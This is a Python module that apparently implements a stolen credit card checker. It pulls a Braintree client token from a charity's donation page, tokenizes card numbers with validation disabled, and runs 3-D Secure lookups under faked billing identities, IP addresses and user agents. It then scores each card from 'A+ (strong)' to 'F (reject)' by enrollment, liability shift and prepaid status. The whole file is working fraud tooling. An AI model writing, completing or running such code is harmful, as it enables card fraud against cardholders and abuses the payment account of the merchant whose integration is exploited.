from __future__ import annotations
import base64, json, random, re, time
from typing import Any, Dict, Optional, Tuple
import requests
from faker import Faker

from config import SITE_URL, DONATE_URL, BRAINTREE_GQL, BRAINTREE_API

fake = Faker()

STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "NOT_ENROLLED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}

def luhn_ok(n: str) -> bool:
    if not n.isdigit():
        return False
    s, alt = 0, False
    for ch in reversed(n):
        d = ord(ch) - 48
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        s += d
        alt = not alt
    return s % 10 == 0

def lookup_bin(bin_num: str) -> str:
    try:
        r = requests.get(
            f"https://lookup.binlist.net/{bin_num}",
            headers={"Accept-Version": "3", "User-Agent": "Mozilla/5.0"},
            timeout=6,
        )
        if r.status_code == 429:
            return "UNKNOWN BIN"
        d = r.json()
        scheme = d.get("scheme", "UNKNOWN").upper()
        typ = d.get("type", "UNKNOWN").upper()
        bank = (d.get("bank") or {}).get("name", "GENERIC").upper()
        cc = (d.get("country") or {}).get("alpha2", "XX").upper()
        pre = " | PREPAID" if d.get("prepaid") else ""
        return f"{scheme} {typ} · {bank} ({cc}){pre}"
    except Exception:
        return "UNKNOWN BIN"

def detect_brand(cc: str) -> str:
    if cc.startswith("4"): return "VISA"
    if cc.startswith("5"): return "MASTERCARD"
    if cc.startswith("3"): return "AMEX"
    if cc.startswith("6"): return "DISCOVER"
    return "UNKNOWN"

def extract_auth(sess: requests.Session) -> Tuple[Optional[str], Optional[str]]:
    try:
        r = sess.get(DONATE_URL, timeout=20)
        m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text) or \
            re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
        if m:
            data = json.loads(base64.b64decode(m.group(1)).decode("utf-8"))
            return data.get("authorizationFingerprint"), data.get("merchantId")
    except Exception:
        pass
    return None, None

def tokenize_card(sess, auth, cc, mm, yy, cvv):
    if len(yy) == 2:
        yy = "20" + yy
    body = {
        "clientSdkMetadata": {"source": "client", "integration": "custom", "sessionId": str(fake.uuid4())},
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }",
        "variables": {"input": {
            "creditCard": {"number": cc, "expirationMonth": mm, "expirationYear": yy, "cvv": cvv},
            "options": {"validate": False},
        }},
        "operationName": "TokenizeCreditCard",
    }
    r = sess.post(
        BRAINTREE_GQL,
        headers={
            "User-Agent": fake.user_agent(), "Accept": "application/json",
            "Authorization": f"Bearer {auth}", "Braintree-Version": "2018-05-10",
            "Content-Type": "application/json",
        },
        json=body, timeout=30,
    )
    d = r.json()
    if "errors" in d:
        return None, None, None, d["errors"][0].get("message", "Unknown")
    t = d["data"]["tokenizeCreditCard"]
    return t["token"], t["creditCard"].get("last4", ""), t["creditCard"].get("brandCode", "VISA"), None

def lookup_3ds(sess, auth, merch, token, cc):
    url = f"{BRAINTREE_API}/merchants/{merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
    payload = {
        "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
        "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
        "browserScreenHeight": 800, "browserScreenWidth": 360,
        "browserTimeZone": -345, "deviceChannel": "Browser",
        "additionalInfo": {
            "ipAddress": fake.ipv4(), "billingLine1": "New York", "billingCity": "New York",
            "billingState": "NY", "billingPostalCode": "10080", "billingCountryCode": "US",
            "billingPhoneNumber": "998773772", "billingGivenName": "John", "billingSurname": "Doe",
            "email": f"john{random.randint(100, 999)}@gmail.com",
        },
        "bin": cc[:6], "dfReferenceId": f"0_{fake.uuid4()}",
        "clientMetadata": {
            "requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
            "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
            "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
            "issuerDeviceDataCollectionResult": True,
        },
        "authorizationFingerprint": auth, "braintreeLibraryVersion": "braintree/web/3.115.1",
        "_meta": {
            "merchantAppId": "cllsupport.org.uk", "platform": "web", "sdkVersion": "3.115.1",
            "source": "client", "integration": "custom", "integrationType": "custom",
            "sessionId": str(fake.uuid4()),
        },
    }
    r = sess.post(
        url,
        headers={"User-Agent": fake.user_agent(), "Accept": "application/json", "Content-Type": "application/json"},
        json=payload, timeout=45,
    )
    if r.status_code in (200, 201) and r.text.strip():
        try:
            return r.json()
        except Exception:
            return {}
    return {}

def parse_status(lookup):
    try:
        return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
    except Exception:
        s = json.dumps(lookup)
        for k in STATUS_MAP:
            if k in s:
                return k
    return "no_response"

def get_enrolled(lookup, code):
    try:
        e = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
        if e == "Y": return "ENROLLED"
        if e == "N": return "NOT_ENROLLED"
        if e == "U": return "UNKNOWN"
    except Exception:
        pass
    return {
        "authenticate_successful": "ENROLLED",
        "authenticate_attempt_successful": "ENROLLED",
        "challenge_required": "ENROLLED",
        "authenticate_frictionless_failed": "ENROLLED",
        "lookup_card_error": "NOT_ENROLLED",
        "authenticate_rejected": "NOT_ENROLLED",
        "lookup_error": "NOT_ENROLLED",
        "authenticate_unavailable": "NOT_ENROLLED",
        "authenticate_error": "NOT_ENROLLED",
        "no_response": "UNKNOWN",
    }.get(code, "UNKNOWN")

def fraud_score(lookup, code, enrolled, brand, bin_info):
    score, reasons = 50, []
    if enrolled == "ENROLLED": score += 15; reasons.append("3ds_enrolled")
    elif enrolled == "NOT_ENROLLED": score += 5; reasons.append("not_enrolled")
    else: score -= 5; reasons.append("enrolled_unknown")
    if code == "authenticate_successful": score += 30; reasons.append("auth_ok")
    elif code == "authenticate_attempt_successful": score += 20; reasons.append("attempt_ok")
    elif code == "challenge_required": score += 10; reasons.append("otp_req")
    elif code == "authenticate_frictionless_failed": score += 5; reasons.append("frictionless_fail")
    elif code in ("lookup_card_error", "authenticate_rejected", "lookup_error"):
        score -= 20; reasons.append("issuer_reject")
    elif code == "no_response": score -= 15; reasons.append("no_response")
    try:
        info = lookup.get("paymentMethod", {}).get("threeDSecureInfo", {}) or {}
        li = str(info.get("liabilityShifted", "")).lower()
        if li == "true": score += 15; reasons.append("liability_shifted")
        elif li == "false": score -= 10; reasons.append("liability_held")
        if info.get("liabilityShiftPossible") is False:
            score -= 5; reasons.append("no_liability_shift")
    except Exception:
        pass
    bi = (bin_info or "").upper()
    if "PREPAID" in bi: score -= 15; reasons.append("prepaid")
    if "DEBIT" in bi: score -= 5; reasons.append("debit")
    if "CREDIT" in bi: score += 5; reasons.append("credit")
    if "UNKNOWN" in bi: score -= 5; reasons.append("unknown_bin")
    score = max(0, min(100, score))
    rating = (
        "A+ (strong)" if score >= 85 else
        "A (good)" if score >= 75 else
        "B (fair)" if score >= 60 else
        "C (risky)" if score >= 45 else
        "D (weak)" if score >= 30 else
        "F (reject)"
    )
    return score, rating, ",".join(reasons)

def check_card(sess: requests.Session, auth: str, merch: str, card_input: str) -> Dict[str, Any]:
    parts = card_input.strip().replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "INVALID_FORMAT", "brand": "UNKNOWN",
                "last4": "0000", "bin_info": None, "time": 0, "enrolled": "UNKNOWN",
                "score": 0, "rating": "-", "reasons": ""}
    cc, mm, yy, cvv = parts[0], parts[1].zfill(2), parts[2], parts[3]
    t0 = time.time()
    bin_info = lookup_bin(cc[:6])
    token, last4, brand, err = tokenize_card(sess, auth, cc, mm, yy, cvv)
    if not token:
        sc, rt, rs = fraud_score({}, "tokenize_failed", "UNKNOWN", detect_brand(cc), bin_info or "")
        return {"status": "FAILED", "message": err or "TOKEN_FAILED", "brand": detect_brand(cc),
                "last4": cc[-4:], "bin_info": bin_info, "time": time.time() - t0,
                "enrolled": "UNKNOWN", "score": sc, "rating": rt, "reasons": rs}
    lookup = lookup_3ds(sess, auth, merch, token, cc)
    code = parse_status(lookup)
    st = STATUS_MAP.get(code, "UNKNOWN")
    enr = get_enrolled(lookup, code)
    sc, rt, rs = fraud_score(lookup, code, enr, brand, bin_info or "")
    return {"status": st, "message": code, "brand": brand, "last4": last4,
            "bin_info": bin_info, "enrolled": enr, "time": time.time() - t0,
            "score": sc, "rating": rt, "reasons": rs}
